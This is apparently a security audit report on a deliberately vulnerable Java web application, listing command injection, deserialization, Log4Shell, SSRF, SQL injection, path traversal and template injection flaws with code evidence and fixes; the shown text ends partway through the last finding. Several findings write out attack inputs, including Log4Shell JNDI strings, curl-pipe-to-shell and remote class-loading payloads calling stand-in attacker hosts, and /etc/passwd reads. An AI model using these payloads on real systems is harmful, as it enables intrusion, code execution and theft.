
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry exposed on all interfaces accepting arbitrary serialized objects
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (also CWE-284 for missing access control on the service)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 with no authentication and, by default, `UnicastRemoteObject.exportObject` binds to all network interfaces (0.0.0.0). Any host that can reach the port can connect and submit arbitrary serialized Java objects to both the RMI registry and the remote object endpoint. Java RMI endpoints deserialize untrusted stream data before any application-level validation, so if the application classpath contains known deserialization gadget chains (e.g., Commons-Collections, CommonsBeanutils, Groovy — commonly present in large applications), an attacker can achieve remote code execution using public tooling such as ysoserial (JRMP/registry attack vectors). Even without gadget chains on the classpath, the exposed registry allows unauthenticated enumeration and invocation of all bound remote objects, violating least privilege. Impact ranges from information disclosure to full RCE; remediation is to restrict binding to a loopback/internal interface, apply RMI authentication/SSL (`java.rmi.server.hostname`, RMIClientSocketFactory/ RMIServerSocketFactory, JMX-style authenticators), and ensure no gadget libraries are on the classpath.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via user-controlled `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:25-31`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The unauthenticated HTTP GET parameter `filepath` is concatenated directly into a command string passed to `sh -c`, so the full shell is invoked with attacker-controlled input. A request such as `/codeinject?filepath=/tmp;cat /etc/passwd` or using backticks/`$(...)` executes arbitrary operating-system commands on the server. Since the command output (`process.getInputStream()`) is returned in the HTTP response, this is an interactive remote code execution primitive: the attacker can read files, exfiltrate data, and pivot into the internal network with the privileges of the application process. No sanitization, allow-listing, or use of `ProcessBuilder` argument-array form (which would avoid shell interpretation) is performed.

### [CRITICAL] OS Command Injection via `Host` request header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:40-48`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `Host` HTTP header is fully attacker-controlled and is concatenated into a shell command executed via `sh -c`. By sending `Host: hacked by joychou;cat /etc/passwd` (as documented in the code comment) or any header containing shell metacharacters (`;`, `|`, `&&`, `$()`), an unauthenticated remote attacker executes arbitrary commands on the server and receives the command output in the response body, because the process output is returned directly. This is unauthenticated remote code execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: attacker-controlled Origin reflected with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942 (Permissive Crossdomain Policy / Untrusted CORS origin reflection)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
return info;
```
- **Explanation**: The `/cors/vuln/origin` endpoint copies the raw `Origin` request header into the `Access-Control-Allow-Origin` response header and simultaneously sets `Access-Control-Allow-Credentials: true`. An attacker hosting a malicious page can issue a cross-origin `fetch`/XHR to this endpoint with `credentials: 'include'` and an arbitrary `Origin` header (set by the browser). The server reflects the attacker's origin as allowed, so the browser permits the attacker's JavaScript to read the full response — including any authenticated, sensitive user data this endpoint returns when the victim's session cookie is attached. This effectively defeats the Same-Origin Policy for authenticated victims. The reflected-origin-plus-credentials pattern is a textbook broken CORS policy: the origin whitelist is non-existent rather than merely too broad.

### [MEDIUM] CORS wildcard `Access-Control-Allow-Origin: *` exposes sensitive data to any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
return info;
```
- **Explanation**: The `/cors/vuln/setHeader` endpoint returns a globally readable CORS policy (`*`), meaning JavaScript on any website can issue a cross-origin request to it and read the complete response body without restriction. Because the response contains personal data (`{"name": "JoyChou", "phone": "18200001111"}`) or, more generally, whatever the endpoint serves, any third-party origin can silently exfiltrate it to its own server. Note that the same wildcard pattern combined with session authentication (if applied to credentialed endpoints) would be even more severe; as shown, the impact is cross-origin disclosure of the endpoint's data to arbitrary sites. A whitelist of trusted origins should be used instead of `*`.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java native deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:48-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie is fully attacker-controlled, base64-decoded, and passed directly to native `ObjectInputStream.readObject()` with no class filtering. Any unauthenticated user can supply a serialized gadget-chain payload (e.g., ysoserial `CommonsCollections5`, as the code's own comment demonstrates) to execute arbitrary commands on the server (RCE). The endpoint is even self-documenting as a deserialization RCE ("Deserialize RCE using Commons-Collections gadget").

### [CRITICAL] Jackson polymorphic deserialization (enableDefaultTyping) allowing RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90-93`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` on a mapper that deserializes an HTTP request parameter (`payload`) into `Object.class` allows the attacker to specify arbitrary classes via `["class.name", {...}]` JSON. Combined with a Jackson gadget class present on the classpath (the commented-out `org.jsecurity.realm.jndi.JndiRealmFactory` JNDI example in the code illustrates this), an unauthenticated attacker achieves remote code execution, e.g., by instantiating a JNDI-connecting class for remote class loading. `enableDefaultTyping` must never be used on untrusted input.

### [MEDIUM] Blacklist-based deserialization filter is a bypassable defense
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secure" endpoint still deserializes fully attacker-controlled cookie data and only relies on `AntObjectInputStream`'s blacklist of known gadget classes (the javadoc itself admits the fix is upgrading commons-collections). Deny-list class filtering is well known to be bypassable — gadget chains exist in many libraries beyond any static blacklist (e.g., commons-beanutils, Jython, Hibernate, C3P0, JDK-only gadgets), and any class on the classpath not in the list can be abused. Impact remains RCE for an attacker who uses a gadget not covered by the blacklist; a whitelist-based resolution (look-ahead deserialization allowing only expected types) or elimination of deserialization of untrusted input is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson unsafe deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    // 将post提交的string转换为json
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
}
```
- **Explanation**: The endpoint `/fastjson/deserialize` passes fully attacker-controlled POST body data directly into `JSON.parseObject()`. If the fastjson version in use does not have `AutoType` fully disabled (versions prior to the safe-mode hardening, e.g. < 1.2.68 without safe mode, or configurations with autoType enabled via `ParserConfig.setAutoTypeSupport(true)` or a whitelist that includes `com.sun.*` gadgets), an attacker can submit a JSON payload with an `@type` directive to instantiate arbitrary classes and trigger known gadget chains such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` (which requires `Feature.SupportNonPublicField`, as demonstrated by the payload in `main()` of this very class) or JNDI-based gadgets (`JdbcRowSetImpl`) resulting in arbitrary code execution / RCE on the server. The presence of a working `TemplatesImpl` exploit payload hardcoded in `main()` (lines 30-34) confirms the developer's own gadget chain works against this parser configuration; only the `SupportNonPublicField` feature gate differs. Impact: unauthenticated (endpoint has no authentication shown) remote code execution with the privileges of the application server.

Additionally note the file itself embeds a complete RCE gadget payload:
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:32-33`
- **CWE**: CWE-502
- **Evidence**:
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAo...\"] ...";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `main()` method explicitly demonstrates exploitation by enabling `Feature.SupportNonPublicField` and deserializing a `TemplatesImpl` bytecode gadget that executes `open -a Calculator` (a classic RCE PoC). Shipping this code indicates that deserialization of attacker-controlled JSON with autotype gadget classes is intentionally possible; if any production code path enables this feature or an equivalent autoType configuration, the endpoint at line 23 becomes directly exploitable for RCE.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Unrestricted path traversal — arbitrary file write via `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62-63`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
// Get the file and save it somewhere
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The client-controlled original filename is concatenated directly to the upload directory with no sanitization or filename canonicalization. An attacker submits a multipart upload where the filename is `../../../etc/cron.d/pwn` (or `../../webapps/app/shell.jsp`, etc.) with arbitrary content. `Files.write()` then writes attacker-controlled bytes to any location writable by the application process, resulting in remote code execution (e.g., dropping a JSP webshell into the web root, overwriting cron jobs, SSH keys, or application configuration files). This endpoint performs no content, suffix, or MIME validation at all, so exploitation is trivial.

### [HIGH] Path traversal in the "picture-only" upload bypasses the whitelist to write files outside `/tmp/`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92,144-145`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even though this endpoint enforces a suffix whitelist, MIME blacklist, and an `ImageIO` content check, the final write path is still built from the unsanitized original filename. An attacker uploads a *genuine* image file with filename `../../some/webroot/dir/malicious.jpg`. The suffix `.jpg` passes the whitelist, a benign Content-Type passes the blacklist, and the valid image content passes the `isImage()` check — but the file is written to an attacker-chosen directory instead of `/tmp/`. This allows overwriting image resources served by the application (stored XSS if images are rendered inline), poisoning caches, or overwriting image files consumed by privileged processes. The suffix whitelist gives no protection because the traversal lets the attacker pick the location, and the whitelist only constrains the final extension.

### [HIGH] Arbitrary file deletion via path traversal in error-handling paths
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107,125,136,148` (with `deleteFile` at 157-166)
- **CWE**: CWE-22 / CWE-73 (External Control of File Name or Path)
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
...
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: `filePath` is derived from the client-supplied original filename without any traversal sanitization, and it is passed to `deleteFile()`, which calls `File.delete()` on it. In every validation-failure branch (bad suffix, bad MIME, failed write), the code deletes the file at the attacker-controlled path. An attacker uploads a file with original filename `../../home/user/.bashrc` (suffix `.bashrc` fails the whitelist) or `../../../etc/some-config.jpg` with a disallowed MIME type, causing the server to delete an arbitrary file it has permission to remove. This can be used to destroy data, delete application configuration, break `authorized_keys`, or sabotage other users' files — a denial-of-service and integrity primitive with no authentication on the endpoint.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Session JWT cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT token that represents the authenticated user's identity is stored in a cookie that is never marked `HttpOnly`. Any XSS vulnerability elsewhere in the application (or any injected script on the same origin) can read `document.cookie` and exfiltrate the `USER_COOKIE` JWT, allowing the attacker to impersonate the victim by replaying the token for its full 1-day lifetime (`setMaxAge(86400)`), since the cookie is set with `Path=/` and is sent on every request. Setting `cookie.setHttpOnly(true)` alongside the existing `setSecure(true)` call would mitigate this.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI injection via user-controlled input logged with Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The HTTP request parameter `token` (bound automatically by Spring from `?token=...`) is passed directly into `logger.error()`. If the application uses a vulnerable version of Log4j 2 (2.0-beta9 – 2.14.1, per CVE-2021-44228 / CVE-2021-45046), the message lookup feature interpolates `${...}` expressions in the logged string. An attacker sends `GET /log4j?token=${jndi:ldap://attacker.com/exploit}` and Log4j performs a JNDI lookup, fetching and deserializing/loading a remote class from the attacker-controlled LDAP/RMI server, resulting in unauthenticated Remote Code Execution (RCE) on the server. The vulnerability is triggered whenever the error level is enabled for this logger (as indicated by the code comment), and it is trivially reachable over the network through this endpoint. Remediation: upgrade to Log4j 2.17+ (or 2.15/2.16 with mitigations), set `log4j2.formatMsgNoLookups=true`, or remove the vulnerable dependency.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated path traversal leading to arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(imgFile)` and `Files.readAllBytes()` with no validation or normalization, and no authentication/authorization is enforced on the endpoint. An attacker can supply absolute paths (e.g. `/etc/passwd`) or relative traversal sequences (e.g. `../../../../../etc/passwd`, as the in-code comment itself demonstrates) to read any file readable by the application process, including configuration files, private keys, or application source containing credentials. The file contents are returned Base64-encoded in the HTTP response, giving direct exfiltration. The sibling `/path_traversal/sec` endpoint shows the fix pattern (`SecurityUtil.pathFilter`), but the `/vul` endpoint lacks it entirely.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via user-controlled QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` without any sandboxing or restriction. QLExpress expressions can invoke arbitrary Java methods, so an attacker can achieve full remote code execution by, e.g., loading a remote class as hinted in the code's own comment:

```
POST /vuln1
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```

Other payloads such as `Runtime.getRuntime().exec("...")` via reflection also work. Since the endpoint appears unauthenticated, this gives an unauthenticated attacker complete control over the server (code execution, data exfiltration, lateral movement). The `/sec` endpoint demonstrates the correct mitigation (forbid security-risk method invocation plus a method allowlist), which is entirely absent from `/vuln1`.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` on an unauthenticated `GET` endpoint. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any command, e.g. `?cmd=sh -c curl attacker.com|sh`) and gets arbitrary command execution with the privileges of the application; command output is even returned in the HTTP response, allowing full exfiltration of data.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: Although `ProcessBuilder` is used with an array (which normally avoids shell interpretation), the user-controlled `cmd` is passed as the string executed **by** `/bin/sh -c`, so shell metacharacters are fully interpreted. An attacker sends `GET /rce/ProcessBuilder?cmd=cat /etc/passwd` to execute arbitrary shell commands and read the output from the response.

### [CRITICAL] Remote Code Execution via Nashorn JS Engine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94 (also SSRF, CWE-918)
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is embedded into a `load("<url>")` script evaluated by the Nashorn engine. Nashorn's `load()` can fetch a remote script over HTTP and execute it with full Java bridge access (`java.lang.Runtime`, etc.). An attacker hosts a JS file (e.g. `var x = java.lang.Runtime.getRuntime().exec("...")`), points `GET /rce/jscmd?jsurl=http://attacker/x.js` at it, and achieves arbitrary code execution. The injected quote allows breaking out of the string as well. This is an intentionally unauthenticated RCE primitive.

### [CRITICAL] Unsafe SnakeYAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml().load()` instantiates arbitrary Java classes from YAML tags. An attacker supplies a gadget such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]]]]` as the `content` GET parameter, causing the server to download and instantiate attacker-supplied classes — resulting in unauthenticated remote code execution (the documented artsploit/yaml-payload gadget executes arbitrary code in a constructor).

### [CRITICAL] Arbitrary Code Execution via GroovyShell Evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` request parameter is evaluated directly as Groovy code, which has unrestricted access to the JVM and operating system. `GET /rce/groovy?content="whoami".execute().text` (or `"rm -rf /".execute()`) yields arbitrary command execution with no authentication required.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection in JDBC Statement query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query executed via `Statement`. An attacker can send e.g. `?username=joychou' or '1'='1' -- ` to bypass the WHERE clause, or use UNION/stacked techniques to extract arbitrary data from the `users` table (including password hashes) or other tables. Query results are returned directly to the user, making full data exfiltration trivial. Impact: unauthenticated database data disclosure and potentially data modification depending on DB driver configuration (multi-statement execution).

### [HIGH] SQL Injection despite use of PreparedStatement (unparameterized query string)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: The user-controlled `username` parameter is concatenated into the SQL string *before* being passed to `prepareStatement`, so no parameterization occurs. Payloads like `?username=joychou' or 'a'='a` alter the query logic and allow arbitrary data extraction, exactly the same as a plain `Statement` injection. This illustrates that using the PreparedStatement API alone does not mitigate injection when placeholders (`?`) are not used.

### [HIGH] MyBatis SQL Injection via `${...}` substitution in mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:181-184`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The controller passes raw user input to a MyBatis mapper method (`findByUserNameVuln01`) whose XML uses `${username}` string substitution instead of `#{}` parameter binding (documented in the comment: `username = 'joychou' or '1'='1'`). Because the result is a `List<User>` returned to the client, an attacker can inject `' or '1'='1` or UNION-based payloads to dump the entire `users` table, including password columns. Impact: unauthenticated data exfiltration.

### [HIGH] MyBatis SQL Injection via `${...}` substitution in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:191-194`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper builds `username like '%${username}'`-style SQL (per the comment: `like '%joychou' or '1'='1%'`), interpolating user input directly into the statement. An attacker supplies `?username=%' or '1'='1` (or UNION variants) to break out of the LIKE literal and return/extract arbitrary rows from the database. Impact: full table disclosure of user records including passwords.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause via `${}` in the mapper (`order by ${sort}`), where parameter binding is not possible. Since the injected value controls column ordering, an attacker can use boolean/error-based or time-based blind injection (e.g. `?sort=(case when (select substr(password,1,1) from users limit 1)='a' then id else username end)`) to enumerate database contents column by column. Because ORDER BY context prevents direct UNION output in some configurations, exploitation is blind but fully feasible. Impact: unauthenticated extraction of arbitrary database data. Note the "secure" counterpart at line 242 relies on `SecurityUtil.sqlFilter` blacklist filtering, which is a fragile defense, but the vuln03 endpoint itself exposes the injection with no sanitization at all.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery via `/ssrf/urlConnection/vuln` (no URL validation, arbitrary protocol)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker-controlled `url` parameter is passed directly to `HttpUtils.URLConnection` with no protocol or host validation. Since `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` and other protocols, an attacker can request `?url=file:///etc/passwd` to read arbitrary local files, or `http://169.254.169.254/latest/meta-data/` to steal cloud instance credentials from the metadata service. The response body is returned to the attacker, making this a fully exploitable read-SSRF/local-file-disclosure primitive.

### [CRITICAL] Server-Side Request Forgery via `/ssrf/HttpURLConnection/vuln` (no URL validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: User-supplied URL is fetched without any allowlist/blacklist check, so an attacker can probe and read internal services (e.g., Redis, Elasticsearch, internal admin panels) and the response is returned to them. Redirects are followed by default, so even an initially "safe-looking" URL can be redirected to internal targets.

### [CRITICAL] Arbitrary file read / SSRF via `/ssrf/openStream` (no URL validation, `URL.openStream()`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-134`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: No `SecurityUtil` check or protocol restriction is applied before `new URL(url).openStream()`. An attacker can supply `file:///etc/passwd` (or Windows paths) and the file contents are streamed directly back in the HTTP response, yielding arbitrary local file read. `http://`/`ftp://` URLs additionally allow blind/Full-response SSRF against internal network hosts. The streamed content is attacker-visible, so the impact includes reading credentials, configuration files, and internal service responses.

### [HIGH] Server-Side Request Forgery via `/ssrf/HttpSyncClients/vuln` (no URL validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The raw user-controlled URL is passed to an async HTTP client with no validation and redirects followed by default. Attackers can reach internal-only services and exfiltrate their responses, or pivot from this server into the internal network.

### [HIGH] Server-Side Request Forgery via `/ssrf/hutool/vuln` (no URL validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` fetches the fully attacker-controlled URL with no checks; the body is returned to the attacker, enabling internal network scanning, metadata-service credential theft, and interaction with unauthenticated internal endpoints.

### [HIGH] Server-Side Request Forgery via `/ssrf/restTemplate/vuln2` (no URL validation, redirects followed)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which bans redirects), this endpoint uses `httpService.RequestHttp`, which follows redirects, and performs no URL/host validation. An attacker can request any URL including internal addresses and receive the response body.

### [HIGH] Server-Side Request Forgery via `/ssrf/restTemplate/vuln1` (no URL/host validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277-282`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: Even though redirects are banned, the destination URL is entirely attacker-controlled with no protocol allowlist or internal-IP blacklist. The attacker can directly request internal services (e.g., `http://127.0.0.1:8080/...`, cloud metadata endpoints) and read the responses, which is sufficient for a full SSRF.

### [HIGH] DNS rebinding bypass of SSRF check via `/ssrf/dnsrebind/vuln` (TOCTOU between check and request)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (also CWE-367-style TOCTOU)
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL is validated (DNS resolved) once, then `HttpUtil.get(url)` resolves DNS *again* when making the request. Because DNS caching is disabled (TTL set to 0) and no pinned resolved IP is used, an attacker controlling an authoritative DNS server can return a safe public IP during `checkSSRFWithoutRedirect` and rebind the hostname to `127.0.0.1`, `169.254.169.254`, or another internal address for the actual request, bypassing the check entirely. The response body is returned to the attacker.

### [MEDIUM] Reflected content of exception messages returned to client in "secured" endpoints (error-based oracle / info disclosure)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:61-62` (same pattern at 79, 102, 158, 174, 193, 213, 232, 251)
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SSRFException | IOException e) {
    return e.getMessage();
} finally {
    SecurityUtil.stopSSRFHook();
}
```
- **Explanation**: Raw exception messages (including underlying `IOException` messages with resolved hostnames, ports, and connection errors such as `Connection refused` / `Unknown host`) are returned directly to the attacker. In the `/sec` endpoints this gives an attacker a reliable oracle to enumerate internal hosts and ports (e.g., distinguish closed vs. open internal ports by the differing messages), partially undermining the SSRF protection and leaking internal topology.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94 (Code Injection)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
